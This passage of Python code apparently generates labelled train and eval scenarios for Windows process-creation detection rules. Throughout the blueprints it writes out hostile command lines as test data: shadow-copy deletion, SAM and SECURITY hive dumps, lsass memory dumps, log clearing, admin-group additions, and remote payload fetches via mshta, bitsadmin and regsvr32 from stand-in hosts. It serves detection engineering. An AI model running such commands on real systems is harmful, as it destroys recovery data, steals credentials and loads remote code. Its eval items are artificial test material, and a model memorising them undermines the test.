        cmd_variants=[
            (f'schtasks.exe /create /tn "SyncCheck" /tr "C:{p1}{f1}" /sc onlogon', "C:\\Windows\\System32\\"),
            (
                f'schtasks.exe /create /tn "CacheMaint" /tr "C:\\Users\\alice{p2}{f2}" /sc daily /st 09:00',
                "C:\\Users\\alice\\",
            ),
            (f'schtasks /create /f /tn "MetricsJob" /tr "C:{p1}{f2}" /sc minute /mo 30', "C:\\Users\\Public\\"),
            (f'schtasks.exe /create /tn "UpdaterTask" /tr "C:\\Users\\bob{p2}{f1}" /sc onstart', "C:\\Users\\bob\\"),
            (
                f'schtasks.exe /create /tn "TelemetrySync" /tr "cmd.exe /c C:{p1}{f2}" /sc hourly',
                "C:\\Windows\\System32\\",
            ),
            (
                f'schtasks.exe /create /tn "ReportRunner" /tr "C:\\Users\\carol{p2}{f1}" /sc daily',
                "C:\\Users\\carol\\",
            ),
        ],
        req_cmd_groups=[("all", ["/create"]), ("any", staging)],
        benign_cmds=[
            "schtasks.exe /query /fo LIST /v",
            'schtasks.exe /create /tn "CorpBackup" /tr "C:\\Program Files\\CorpBackup\\agent.exe" /sc daily',
            'schtasks.exe /delete /tn "OldJob" /f',
            'schtasks.exe /run /tn "Microsoft\\Windows\\Defrag\\ScheduledDefrag"',
        ],
        exclude_users=["NT AUTHORITY\\SYSTEM", excl_user],
    )


def _wpc_train_ps_office(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\ops_admin", "CORP\\svc_macro"))
    return _make_wpc_cmd_family(
        rng,
        title="Encoded PowerShell Spawned by Office Application",
        summary="Detect powershell.exe or pwsh.exe launched with encoded command parameters directly by Microsoft Office applications.",
        images=[
            ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "PowerShell.EXE"),
            ("C:\\Program Files\\PowerShell\\7\\pwsh.exe", "pwsh.dll"),
        ],
        cmd_variants=[
            (
                "powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ==",
                "C:\\Users\\alice\\Documents\\",
            ),
            (
                "powershell.exe -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgACcAZABpAGEAZwAnAA==",
                "C:\\Users\\bob\\Downloads\\",
            ),
            ("pwsh.exe -NoProfile -ec RwBlAHQALQBQAHIAbwBjAGUAcwBzAA==", "C:\\Users\\carol\\Documents\\"),
            ("powershell.exe -w hidden -enc RwBlAHQALQBDAGgAaQBsAGQASQB0AGUAbQA=", "C:\\Users\\dave\\Desktop\\"),
            ("pwsh.exe -EncodedCommand UwB0AGEAcgB0AC0AUwBsAGUAZQBwACAAMQAwAA==", "C:\\Users\\erin\\Documents\\"),
            ("powershell.exe -NoLogo -ec UwBlAHQALQBMAG8AYwBhAHQAaQBvAG4A", "C:\\Users\\frank\\Downloads\\"),
        ],
        req_cmd_groups=[("any", ["-enc ", "-encodedcommand", "-ec "])],
        benign_cmds=[
            "powershell.exe -NoProfile -Command Get-Date",
            "pwsh.exe -File C:\\Program Files\\CorpAddin\\format_sheet.ps1",
            "powershell.exe -ExecutionPolicy Bypass -File C:\\Scripts\\report.ps1",
        ],
        require_parents=[
            ("C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "WINWORD.EXE /n report.docx"),
            ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "EXCEL.EXE budget.xlsx"),
            ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "OUTLOOK.EXE"),
        ],
        exclude_users=[excl_user],
    )


def _wpc_train_vssadmin(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_backup", "CORP\\svc_dr"))
    return _make_wpc_cmd_family(
        rng,
        title="Volume Shadow Copy Deletion via Vssadmin",
        summary="Detect vssadmin.exe deleting volume shadow copies to inhibit system recovery.",
        images=[("C:\\Windows\\System32\\vssadmin.exe", "VSSADMIN.EXE")],
        cmd_variants=[
            ("vssadmin.exe delete shadows /all /quiet", "C:\\Windows\\System32\\"),
            ("vssadmin delete shadows /for=C: /oldest /quiet", "C:\\Windows\\System32\\"),
            ("vssadmin.exe Delete Shadows /All /Quiet", "C:\\Users\\Public\\"),
            ("vssadmin.exe delete shadows /for=D: /all", "C:\\Windows\\Temp\\"),
            ("vssadmin delete shadows /for=C: /quiet", "C:\\Windows\\System32\\"),
            (
                "vssadmin.exe delete shadows /shadow={11223344-5566-7788-99aa-bbccddeeff00} /quiet",
                "C:\\Windows\\System32\\",
            ),
        ],
        req_cmd_groups=[("all", ["delete", "shadows"])],
        benign_cmds=[
            "vssadmin.exe list shadows",
            "vssadmin.exe list writers",
            "vssadmin.exe list shadowstorage",
            "vssadmin.exe list providers",
        ],
        exclude_users=[excl_user],
    )


def _wpc_train_net_admin(rng: random.Random) -> ScenarioBlueprint:
    excl_users = [rng.choice(("CORP\\ops_admin", "CORP\\svc_iam")), "NT AUTHORITY\\SYSTEM"]
    return _make_wpc_cmd_family(
        rng,
        title="User Added to Local Administrators Group via Net",
        summary="Detect net.exe or net1.exe adding an account to the local Administrators group for privilege escalation.",
        images=[
            ("C:\\Windows\\System32\\net.exe", "net.exe"),
            ("C:\\Windows\\System32\\net1.exe", "net1.exe"),
        ],
        cmd_variants=[
            ("net.exe localgroup Administrators backup_tmp /add", "C:\\Windows\\System32\\"),
            ("net1.exe localgroup administrators svc_helper /add", "C:\\Users\\Public\\"),
            ("net localgroup Administrators alice /add", "C:\\Windows\\System32\\"),
            ('net1 localgroup "Administrators" temp_ops /add', "C:\\Windows\\Temp\\"),
            ("net.exe localgroup Administrators support01 /add /domain", "C:\\Windows\\System32\\"),
            ("net1.exe localgroup Administrators audit_tmp /add", "C:\\Users\\bob\\"),
        ],
        req_cmd_groups=[("all", ["localgroup", "administrators", "/add"])],
        benign_cmds=[
            "net.exe localgroup Administrators",
            "net.exe user alice",
            'net1.exe localgroup "Remote Desktop Users" bob /add',
            "net.exe localgroup Administrators temp_ops /delete",
        ],
        exclude_users=excl_users,
    )


def _wpc_train_rundll32(rng: random.Random) -> ScenarioBlueprint:
    dirs = rng.choice((["\\AppData\\Local\\Temp\\", "\\Users\\Public\\"], ["\\ProgramData\\", "\\Users\\Public\\"]))
    d1, d2 = dirs[0], dirs[1]
    f1, f2 = _rand_payload(rng, "dll"), _rand_payload(rng, "dll")
    return _make_wpc_cmd_family(
        rng,
        title="Rundll32 Executing DLL from User-Writable Directory",
        summary="Detect rundll32.exe loading DLL modules from non-standard user-writable staging locations.",
        images=[("C:\\Windows\\System32\\rundll32.exe", "RUNDLL32.EXE")],
        cmd_variants=[
            (f"rundll32.exe C:\\Users\\alice{d1}{f1},DllRegisterServer", f"C:\\Users\\alice{d1}"),
            (f"rundll32.exe C:{d2}{f2},StartEntry", f"C:{d2}"),
            (f"rundll32 C:\\Users\\bob{d1}{f2},#1", "C:\\Windows\\System32\\"),
            (f"rundll32.exe C:{d2}{f1},RunCheck", f"C:{d2}"),
            (f'rundll32.exe "C:\\Users\\carol{d1}{f1}",Init', "C:\\Users\\carol\\"),
            (f"rundll32 C:{d2}{f2},Control_RunDLL", "C:\\Windows\\System32\\"),
        ],
        req_cmd_groups=[("any", dirs)],
        benign_cmds=[
            "rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL desk.cpl",
            "rundll32.exe C:\\Windows\\System32\\printui.dll,PrintUIEntry /in",
            "rundll32.exe C:\\Program Files\\CorpAudio\\driver.dll,Configure",
        ],
        exclude_parents=[
            ("C:\\Windows\\System32\\msiexec.exe", "msiexec.exe /i installer.msi"),
            ("C:\\Program Files\\CorpUpdater\\updater.exe", "updater.exe --silent"),
        ],
    )


def _wpc_train_wmic_remote(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\ops_admin", "CORP\\svc_deploy"))
    ip1, ip2, ip3 = _rand_int_ip(rng), _rand_int_ip(rng), _rand_int_ip(rng)
    return _make_wpc_cmd_family(
        rng,
        title="WMIC Remote Process Creation",
        summary="Detect wmic.exe invoking remote process creation on another host via /node: and process call create.",
        images=[("C:\\Windows\\System32\\wbem\\WMIC.exe", "wmic.exe")],
        cmd_variants=[
            (f'wmic.exe /node:"{ip1}" process call create "cmd.exe /c whoami"', "C:\\Windows\\System32\\"),
            (
                f'wmic /node:{ip2} process call create "powershell.exe -NoP -File C:\\Temp\\a.ps1"',
                "C:\\Users\\alice\\",
            ),
            (
                'wmic.exe /node:"files01.corp.local" process call create "C:\\Users\\Public\\sync.exe"',
                "C:\\Windows\\System32\\",
            ),
            (f'wmic.exe /node:{ip3} /user:CORP\\bob process call create "cmd.exe /c ipconfig"', "C:\\Users\\bob\\"),
            ('wmic /node:"dc02.corp.local" process call create "netstat -ano"', "C:\\Windows\\System32\\"),
            (f'wmic.exe /node:{ip1} process call create "C:\\Windows\\Temp\\check.bat"', "C:\\Users\\carol\\"),
        ],
        req_cmd_groups=[("all", ["/node:", "process", "call", "create"])],
        benign_cmds=[
            "wmic.exe os get caption,version",
            "wmic.exe process get name,processid",
            f"wmic.exe /node:{ip1} computersystem get model",
            "wmic.exe qfe list brief",
        ],
        exclude_users=[excl_user],
    )


def _wpc_train_reg_save(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_backup", "NT AUTHORITY\\SYSTEM"))
    excl_dir = rng.choice(("C:\\Backups\\Registry\\", "D:\\DR_Snapshots\\"))
    return _make_wpc_cmd_family(
        rng,
        title="Registry Credential Hive Dump via Reg Save",
        summary="Detect reg.exe saving SAM, SECURITY, or SYSTEM registry hives for offline credential extraction.",
        images=[("C:\\Windows\\System32\\reg.exe", "reg.exe")],
        cmd_variants=[
            ("reg.exe save hklm\\sam C:\\Users\\Public\\sam.hiv /y", "C:\\Users\\Public\\"),
            ("reg.exe save HKLM\\SECURITY C:\\Windows\\Temp\\sec.hiv", "C:\\Windows\\Temp\\"),
            ("reg save hklm\\system C:\\ProgramData\\sys.hiv /y", "C:\\ProgramData\\"),
            ("reg.exe save HKLM\\SAM C:\\Users\\alice\\AppData\\Local\\Temp\\s.dat", "C:\\Users\\alice\\"),
            ("reg.exe save hklm\\security C:\\Users\\Public\\sec.bak /y", "C:\\Users\\Public\\"),
            ("reg save HKLM\\SYSTEM C:\\Windows\\Temp\\system.save", "C:\\Windows\\Temp\\"),
        ],
        req_cmd_groups=[("all", ["save"]), ("any", ["hklm\\sam", "hklm\\security", "hklm\\system"])],
        benign_cmds=[
            "reg.exe query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion",
            "reg.exe export HKCU\\Software\\CorpApp C:\\Users\\alice\\prefs.reg",
            "reg.exe save HKCU\\Software\\CorpApp C:\\Users\\alice\\app.hiv",
        ],
        exclude_users=[excl_user],
        exclude_cmd_tokens=[excl_dir],
    )


def _wpc_train_nltest(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\ad_health", "CORP\\ops_admin"))
    return _make_wpc_cmd_family(
        rng,
        title="Domain Trust and DC Enumeration via Nltest",
        summary="Detect interactive shell invocations of nltest.exe enumerating Active Directory domain trusts or domain controllers.",
        images=[("C:\\Windows\\System32\\nltest.exe", "nltest.exe")],
        cmd_variants=[
            ("nltest.exe /domain_trusts /all_trusts", "C:\\Users\\alice\\"),
            ("nltest /dclist:corp.local", "C:\\Users\\bob\\"),
            ("nltest.exe /domain_trusts", "C:\\Users\\Public\\"),
            ("nltest.exe /dclist:corp.local /v", "C:\\Windows\\Temp\\"),
            ("nltest /domain_trusts /v", "C:\\Users\\carol\\"),
            ("nltest.exe /dclist:hq.corp.local", "C:\\Users\\dave\\"),
        ],
        req_cmd_groups=[("any", ["/domain_trusts", "/dclist:"])],
        benign_cmds=[
            "nltest.exe /sc_verify:corp.local",
            "nltest.exe /dsgetsite",
            "nltest.exe /query",
        ],
        require_parents=[
            ("C:\\Windows\\System32\\cmd.exe", "cmd.exe"),
            ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe"),
        ],
        exclude_users=[excl_user, "NT AUTHORITY\\SYSTEM"],
    )


def _wpc_train_tar_staging(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_backup", "CORP\\svc_sync"))
    targets = rng.choice((["\\Documents\\", "\\Finance\\"], ["\\Documents\\", "\\HR\\"]))
    t1, t2 = targets[0], targets[1]
    return _make_wpc_cmd_family(
        rng,
        title="Sensitive Folder Archiving via Windows Tar",
        summary="Detect Windows tar.exe creating archive bundles from sensitive user or departmental directories.",
        images=[("C:\\Windows\\System32\\tar.exe", "tar.exe")],
        cmd_variants=[
            (f"tar.exe -czf C:\\Users\\Public\\stage.tgz C:\\Users\\alice{t1}", "C:\\Users\\Public\\"),
            (f"tar.exe -cf C:\\Windows\\Temp\\bundle.tar C:\\Shares{t2}", "C:\\Windows\\Temp\\"),
            (f"tar -czf C:\\ProgramData\\out.tar.gz C:\\Users\\bob{t1}reports", "C:\\ProgramData\\"),
            (f"tar.exe -cf C:\\Users\\Public\\data.tar C:\\Dept{t2}2026", "C:\\Users\\Public\\"),
            (f"tar.exe -czf C:\\Windows\\Temp\\docs.tgz C:\\Users\\carol{t1}", "C:\\Users\\carol\\"),
            (f"tar -cf C:\\ProgramData\\export.tar C:\\Shares{t2}q4", "C:\\ProgramData\\"),
        ],
        req_cmd_groups=[("any", ["-cf", "-czf"]), ("any", targets)],
        benign_cmds=[
            "tar.exe -xf C:\\Users\\alice\\Downloads\\sdk.tar.gz -C C:\\Dev\\",
            "tar.exe -tf C:\\Users\\bob\\Downloads\\release.tgz",
            "tar.exe -czf C:\\Dev\\build.tgz C:\\Dev\\src\\",
        ],
        exclude_users=[excl_user],
    )


def _wpc_eval_mshta(rng: random.Random) -> ScenarioBlueprint:
    excl_dom = rng.choice(("helpdesk.corp.local", "intranet.corp.local"))
    d1, d2, ip1 = _rand_ext_domain(rng), _rand_ext_domain(rng), _rand_ext_ip(rng)
    return _make_wpc_cmd_family(
        rng,
        title="Mshta Remote or Inline Script Execution",
        summary="Detect mshta.exe executing remote HTA payloads over HTTP(S) or inline javascript/vbscript protocol handlers.",
        images=[("C:\\Windows\\System32\\mshta.exe", "MSHTA.EXE")],
        cmd_variants=[
            (f"mshta.exe http://{d1}/portal/info.hta", "C:\\Users\\alice\\"),
            (f"mshta.exe https://{ip1}/stage/app.hta", "C:\\Users\\Public\\"),
            ("mshta.exe \"javascript:var s=new ActiveXObject('WScript.Shell');close()\"", "C:\\Users\\bob\\"),
            ('mshta.exe "vbscript:Execute(\'CreateObject(\\"Wscript.Shell\\"):close\')"', "C:\\Users\\carol\\"),
            (f"mshta https://{d2}/assets/form.hta", "C:\\Users\\dave\\"),
            ('mshta.exe "javascript:eval(1);close()"', "C:\\Windows\\Temp\\"),
        ],
        req_cmd_groups=[("any", ["http://", "https://", "javascript:", "vbscript:"])],
        benign_cmds=[
            "mshta.exe C:\\Program Files\\CorpPortal\\local_menu.hta",
            "mshta.exe C:\\Windows\\System32\\setup_wizard.hta",
            "mshta.exe /?",
        ],
        exclude_cmd_tokens=[excl_dom],
    )


def _wpc_eval_bitsadmin(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_patch", "CORP\\svc_sync"))
    d1, ip1 = _rand_ext_domain(rng), _rand_ext_ip(rng)
    f1, f2 = _rand_payload(rng, "exe"), _rand_payload(rng, "zip")
    return _make_wpc_cmd_family(
        rng,
        title="Bitsadmin Remote File Transfer",
        summary="Detect bitsadmin.exe transferring files from HTTP(S) URLs using /transfer or /addfile switches.",
        images=[("C:\\Windows\\System32\\bitsadmin.exe", "bitsadmin.exe")],
        cmd_variants=[
            (
                f"bitsadmin.exe /transfer job1 /download /priority high http://{d1}/{f1} C:\\Users\\Public\\{f1}",
                "C:\\Users\\Public\\",
            ),
            (f"bitsadmin /addfile syncjob https://{ip1}/{f2} C:\\Windows\\Temp\\{f2}", "C:\\Windows\\Temp\\"),
            (f"bitsadmin.exe /transfer dl2 https://{d1}/pkg/{f2} C:\\ProgramData\\{f2}", "C:\\ProgramData\\"),
            (f"bitsadmin.exe /addfile fetch1 http://{ip1}/bin/{f1} C:\\Users\\Public\\{f1}", "C:\\Users\\Public\\"),
            (
                f"bitsadmin /transfer upd /priority normal http://{d1}/{f2} C:\\Users\\alice\\{f2}",
                "C:\\Users\\alice\\",
            ),
            (f"bitsadmin.exe /addfile job9 https://{d1}/{f1} C:\\Windows\\Temp\\{f1}", "C:\\Windows\\Temp\\"),
        ],
        req_cmd_groups=[("any", ["/transfer", "/addfile"]), ("any", ["http://", "https://"])],
        benign_cmds=[
            "bitsadmin.exe /list /allusers",
            "bitsadmin.exe /info UpdateJob",
            "bitsadmin.exe /reset",
        ],
        exclude_users=["NT AUTHORITY\\SYSTEM", excl_user],
    )


def _wpc_eval_sc_create(rng: random.Random) -> ScenarioBlueprint:
    dirs = rng.choice((["\\Users\\", "\\Temp\\"], ["\\ProgramData\\", "\\Temp\\"]))
    d1, d2 = dirs[0], dirs[1]
    f1, f2 = _rand_payload(rng, "exe"), _rand_payload(rng, "exe")
    return _make_wpc_cmd_family(
        rng,
        title="Windows Service Creation Pointing to Non-Standard Path",
        summary="Detect sc.exe creating a new Windows service whose binPath points to a user-writable or temporary directory.",
        images=[("C:\\Windows\\System32\\sc.exe", "sc.exe")],
        cmd_variants=[
            (f'sc.exe create DiagSvc binPath= "C:{d1}Public\\{f1}" start= auto', "C:\\Windows\\System32\\"),
            (f'sc create CacheSvc binPath= "C:\\Windows{d2}{f2}" start= demand', "C:\\Windows\\System32\\"),
            (f'sc.exe create SyncHelper binPath= "cmd.exe /c C:{d1}alice\\{f1}"', "C:\\Users\\alice\\"),
            (
                f'sc.exe create NetAgent binPath= "C:\\Users\\bob\\AppData\\Local{d2}{f2}" start= auto',
                "C:\\Users\\bob\\",
            ),
            (f'sc create TelemetryMod binPath= "C:{d1}Public\\{f2}"', "C:\\Windows\\System32\\"),
            (f'sc.exe create HealthSvc binPath= "C:\\Windows{d2}{f1}" start= auto', "C:\\Windows\\Temp\\"),
        ],
        req_cmd_groups=[("all", ["create", "binpath="]), ("any", dirs)],
        benign_cmds=[
            "sc.exe query WinDefend",
            'sc.exe create CorpAgent binPath= "C:\\Program Files\\CorpAgent\\agent.exe" start= auto',
            "sc.exe config wuauserv start= demand",
            "sc.exe qc Schedule",
        ],
        exclude_parents=[
            ("C:\\Windows\\System32\\msiexec.exe", "msiexec.exe /i agent.msi"),
            ("C:\\Program Files\\CorpInstaller\\setup.exe", "setup.exe /silent"),
        ],
    )


def _wpc_eval_wevtutil(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_monitor", "CORP\\sec_admin"))
    return _make_wpc_cmd_family(
        rng,
        title="Windows Event Log Cleared via Wevtutil",
        summary="Detect wevtutil.exe clearing Security, System, or Sysmon event logs to cover attacker tracks.",
        images=[("C:\\Windows\\System32\\wevtutil.exe", "wevtutil.exe")],
        cmd_variants=[
            ("wevtutil.exe cl Security", "C:\\Windows\\System32\\"),
            ("wevtutil.exe clear-log System", "C:\\Windows\\System32\\"),
            ("wevtutil cl Microsoft-Windows-Sysmon/Operational", "C:\\Windows\\System32\\"),
            ("wevtutil.exe clear-log Security /bu:C:\\Temp\\s.evtx", "C:\\Windows\\Temp\\"),
            ("wevtutil cl System", "C:\\Users\\Public\\"),
            ("wevtutil.exe clear-log Microsoft-Windows-Sysmon/Operational", "C:\\Windows\\System32\\"),
        ],
        req_cmd_groups=[
            ("any", [" cl ", " clear-log "]),
            ("any", ["Security", "System", "Sysmon/Operational"]),
        ],
        benign_cmds=[
            "wevtutil.exe qe Security /c:10 /f:text",
            "wevtutil.exe gl Application",
            "wevtutil.exe el",
            "wevtutil.exe cl Application",
        ],
        exclude_users=[excl_user],
    )


def _wpc_eval_procdump(rng: random.Random) -> ScenarioBlueprint:
    excl_dir = rng.choice(("C:\\IR_Tools\\", "C:\\Forensics\\"))
    return _make_wpc_cmd_family(
        rng,
        title="LSASS Memory Dump via ProcDump",
        summary="Detect procdump.exe or procdump64.exe invoked with full memory dump flag (-ma) targeting lsass.",
        images=[
            ("C:\\Users\\Public\\procdump.exe", "procdump"),
            ("C:\\Windows\\Temp\\procdump64.exe", "procdump"),
        ],
        cmd_variants=[
            ("procdump.exe -accepteula -ma lsass.exe C:\\Users\\Public\\l.dmp", "C:\\Users\\Public\\"),
            ("procdump64.exe -ma lsass C:\\Windows\\Temp\\mem.dmp", "C:\\Windows\\Temp\\"),
            ("procdump.exe -ma lsass.exe C:\\ProgramData\\out.dmp", "C:\\ProgramData\\"),
            ("procdump64.exe -accepteula -ma lsass C:\\Users\\alice\\dump.dmp", "C:\\Users\\alice\\"),
            ("procdump.exe -ma lsass C:\\Users\\Public\\proc.dmp", "C:\\Users\\Public\\"),
            ("procdump64.exe -ma lsass.exe C:\\Windows\\Temp\\ls.dmp", "C:\\Windows\\Temp\\"),
        ],
        req_cmd_groups=[("all", ["-ma", "lsass"])],
        benign_cmds=[
            "procdump.exe -ma notepad.exe C:\\Temp\\notepad.dmp",
            "procdump64.exe -c 80 -s 5 w3wp.exe C:\\Logs\\w3wp.dmp",
            'procdump.exe -e 1 -f "" myapp.exe',
        ],
        exclude_cmd_tokens=[excl_dir],
    )


def _wpc_eval_psexec(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\ops_admin", "CORP\\svc_deploy"))
    ip1, ip2 = _rand_int_ip(rng), _rand_int_ip(rng)
    return _make_wpc_cmd_family(
        rng,
        title="Remote Execution via PsExec",
        summary="Detect psexec.exe or psexec64.exe launching commands on remote hosts with SYSTEM privileges or EULA bypass.",
        images=[
            ("C:\\Users\\Public\\psexec.exe", "psexec.c"),
            ("C:\\Windows\\Temp\\psexec64.exe", "psexec.c"),
        ],
        cmd_variants=[
            (f"psexec.exe \\\\{ip1} -accepteula -s cmd.exe", "C:\\Users\\Public\\"),
            ("psexec64.exe \\\\files01.corp.local -s powershell.exe -NoP", "C:\\Windows\\Temp\\"),
            (f"psexec.exe \\\\{ip2} -accepteula -u CORP\\alice cmd /c whoami", "C:\\Users\\alice\\"),
            ("psexec64.exe \\\\dc02.corp.local -accepteula -s C:\\Temp\\agent.exe", "C:\\Users\\Public\\"),
            (f"psexec.exe \\\\{ip1} -s -d C:\\Windows\\Temp\\check.bat", "C:\\Windows\\Temp\\"),
            (f"psexec64.exe \\\\{ip2} -accepteula cmd.exe /c ipconfig", "C:\\Users\\bob\\"),
        ],
        req_cmd_groups=[("all", ["\\\\"]), ("any", ["-s ", "-accepteula"])],
        benign_cmds=[
            "psexec.exe /?",
            "psexec64.exe -i notepad.exe",
            "psexec.exe -l C:\\Program Files\\App\\tool.exe",
        ],
        exclude_users=[excl_user],
    )


def _wpc_eval_whoami_web(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_monitor", "CORP\\ci_runner"))
    return _make_wpc_cmd_family(
        rng,
        title="Whoami Privilege Discovery Spawned by Web Server",
        summary="Detect whoami.exe checking token privileges or full identity details when spawned by web or application server processes.",
        images=[("C:\\Windows\\System32\\whoami.exe", "whoami.exe")],
        cmd_variants=[
            ("whoami.exe /priv", "C:\\inetpub\\wwwroot\\"),
            ("whoami.exe /all", "C:\\inetpub\\wwwroot\\api\\"),
            ("whoami /priv /fo list", "C:\\Apache24\\htdocs\\"),
            ("whoami.exe /all /fo csv", "C:\\Tomcat9\\webapps\\ROOT\\"),
            ("whoami /priv", "C:\\inetpub\\wwwroot\\"),
            ("whoami.exe /all", "C:\\Apache24\\bin\\"),
        ],
        req_cmd_groups=[("any", ["/priv", "/all"])],
        benign_cmds=[
            "whoami.exe",
            "whoami.exe /upn",
            "whoami.exe /fqdn",
        ],
        require_parents=[
            ("C:\\Windows\\System32\\inetsrv\\w3wp.exe", "w3wp.exe -ap DefaultAppPool"),
            ("C:\\Apache24\\bin\\httpd.exe", "httpd.exe -k runservice"),
            ("C:\\Tomcat9\\bin\\tomcat9.exe", "tomcat9.exe //RS//Tomcat9"),
        ],
        exclude_users=[excl_user],
    )


def _wpc_fresh_regsvr32(rng: random.Random) -> ScenarioBlueprint:
    excl_dom = rng.choice(("repo.corp.local", "updates.corp.local"))
    d1, d2, ip1 = _rand_ext_domain(rng), _rand_ext_domain(rng), _rand_ext_ip(rng)
    return _make_wpc_cmd_family(
        rng,
        title="Regsvr32 Remote Scriptlet Proxy Execution",
        summary="Detect regsvr32.exe silently fetching and executing remote HTTP(S) scriptlets via /s and /i: flags.",
        images=[("C:\\Windows\\System32\\regsvr32.exe", "REGSVR32.EXE")],
        cmd_variants=[
            (f"regsvr32.exe /s /n /u /i:http://{d1}/mod.sct scrobj.dll", "C:\\Users\\alice\\"),
            (f"regsvr32 /s /i:https://{ip1}/cfg.sct scrobj.dll", "C:\\Users\\Public\\"),
            (f"regsvr32.exe /s /u /i:http://{d2}/stage.sct scrobj.dll", "C:\\Windows\\Temp\\"),
            (f"regsvr32.exe /s /n /i:https://{d1}/check.sct scrobj.dll", "C:\\Users\\bob\\"),
            (f"regsvr32 /s /i:http://{ip1}/run.sct scrobj.dll", "C:\\ProgramData\\"),
            (f"regsvr32.exe /s /u /i:https://{d2}/entry.sct scrobj.dll", "C:\\Users\\carol\\"),
        ],
        req_cmd_groups=[("all", ["/s", "/i:"]), ("any", ["http://", "https://"])],
        benign_cmds=[
            "regsvr32.exe /s C:\\Program Files\\CorpPDF\\viewer.dll",
            "regsvr32.exe /u C:\\Windows\\System32\\oldplugin.dll",
            "regsvr32.exe C:\\Windows\\System32\\vbscript.dll",
        ],
        exclude_cmd_tokens=[excl_dom],
    )


def _wpc_fresh_forfiles(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_maint", "CORP\\ops_admin"))
    return _make_wpc_cmd_family(
        rng,
        title="Indirect Shell Execution via Forfiles",
        summary="Detect forfiles.exe abusing the /c command flag to indirectly launch cmd or powershell.",
        images=[("C:\\Windows\\System32\\forfiles.exe", "forfiles.exe")],
        cmd_variants=[
            ('forfiles.exe /p C:\\Windows\\System32 /m notepad.exe /c "cmd.exe /c whoami"', "C:\\Users\\alice\\"),
            (
                'forfiles /p C:\\Windows\\Temp /m *.tmp /c "powershell.exe -NoP -Command Get-Host"',
                "C:\\Windows\\Temp\\",
            ),
            ('forfiles.exe /p C:\\Users\\Public /c "cmd /c dir C:\\Users"', "C:\\Users\\Public\\"),
            ('forfiles.exe /p C:\\Windows\\System32 /m calc.exe /c "powershell -w hidden -c 1"', "C:\\Users\\bob\\"),
            ('forfiles /p C:\\ProgramData /m *.log /c "cmd.exe /c net user"', "C:\\ProgramData\\"),
            ('forfiles.exe /p C:\\Users\\carol /c "powershell.exe -c Get-Process"', "C:\\Users\\carol\\"),
        ],
        req_cmd_groups=[("all", ["/c"]), ("any", ["cmd", "powershell"])],
        benign_cmds=[
            'forfiles.exe /p C:\\Logs /m *.log /d -30 /c "del @path"',
            "forfiles.exe /p C:\\Archive /m *.bak /d -14",
            'forfiles.exe /p C:\\Reports /m *.csv /c "echo @file"',
        ],
        exclude_users=["NT AUTHORITY\\SYSTEM", excl_user],
    )


def _wpc_fresh_bcdedit(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_imaging", "CORP\\svc_deploy"))
    positives = [
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /set {default} recoveryenabled No",
            parent="C:\\Windows\\System32\\cmd.exe",
            parent_cmd="cmd.exe /c prep.bat",
            user=_rand_user(rng),
            label=1,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit /set {current} recoveryenabled no",
            parent="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            parent_cmd="powershell.exe",
            user=_rand_user(rng),
            label=1,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures",
            parent="C:\\Windows\\System32\\cmd.exe",
            parent_cmd="cmd.exe",
            user=_rand_user(rng),
            label=1,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit /set {current} bootstatuspolicy IgnoreAllFailures",
            parent="C:\\Windows\\System32\\cmd.exe",
            parent_cmd="cmd.exe /c cfg.bat",
            user=_rand_user(rng),
            label=1,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /set recoveryenabled no",
            parent="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            parent_cmd="powershell.exe -NoP",
            user=_rand_user(rng),
            label=1,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /set {bootmgr} bootstatuspolicy ignoreallfailures",
            parent="C:\\Windows\\System32\\cmd.exe",
            parent_cmd="cmd.exe",
            user=_rand_user(rng),
            label=1,
        ),
    ]
    hard_negs = [
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /enum all",
            parent="C:\\Windows\\System32\\cmd.exe",
            parent_cmd="cmd.exe",
            user=_rand_user(rng),
            hard_negative=True,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /set {default} recoveryenabled Yes",
